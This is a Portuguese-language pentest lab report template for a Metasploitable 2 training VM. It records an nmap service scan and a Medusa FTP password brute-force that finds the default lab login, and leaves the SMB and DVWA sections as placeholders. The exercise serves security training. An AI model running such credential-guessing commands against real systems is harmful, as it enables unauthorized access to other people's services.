# Resultados dos testes

Preencha esta página com os resultados efetivamente observados. Não registre sucesso ou falha sem confirmar a saída da ferramenta.

## Reconhecimento — Nmap

**Alvo:** `192.168.56.101`  
**Comando:** `nmap -sV 192.168.56.101`

O resultado compartilhado no acompanhamento identificou 23 portas TCP abertas. Entre os serviços listados estavam FTP nas portas 21 e 2121, SMB nas portas 139 e 445, HTTP nas portas 80 e 8180, além de SSH, Telnet e serviços de banco de dados.

**Interpretação:** o resultado indica uma superfície de serviços ampla no sistema de treinamento. A identificação de versão é um ponto de partida para análise, não prova isolada de vulnerabilidade explorável.

### 2. Teste de autenticação FTP com Medusa

Foi realizado um teste controlado de autenticação no serviço FTP do Metasploitable 2, utilizando o Medusa e uma wordlist local.

**Comando utilizado:**

medusa -h 192.168.56.101 -u msfadmin -P ~/projeto-medusa/wordlists/laboratorio.txt -M ftp -n 21 -t 1

**Resultado obtido:**

ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]

**Conclusão:** O Medusa identificou uma combinação válida de usuário e senha no serviço FTP do ambiente de laboratório.

**Evidência:** 05-medusa-ftp-sucesso.png

**Evidência:** adicionar captura em `Evidencias/`.

## Análise SMB

**Comando(s):** [PREENCHER]  
**Compartilhamentos observados:** [PREENCHER]  
**Acesso anônimo:** [PREENCHER: permitido, negado ou não verificado]  
**Evidência:** adicionar captura em `Evidencias/`.

## Análise DVWA

**Página acessada:** [PREENCHER]  
**Método HTTP e parâmetros observados:** [PREENCHER, se capturados]  
**Resultado:** [PREENCHER]  
**Evidência:** adicionar captura em `Evidencias/`.

## Limitações
Registre aqui etapas não concluídas, resultados que não foram preservados ou limitações do ambiente.
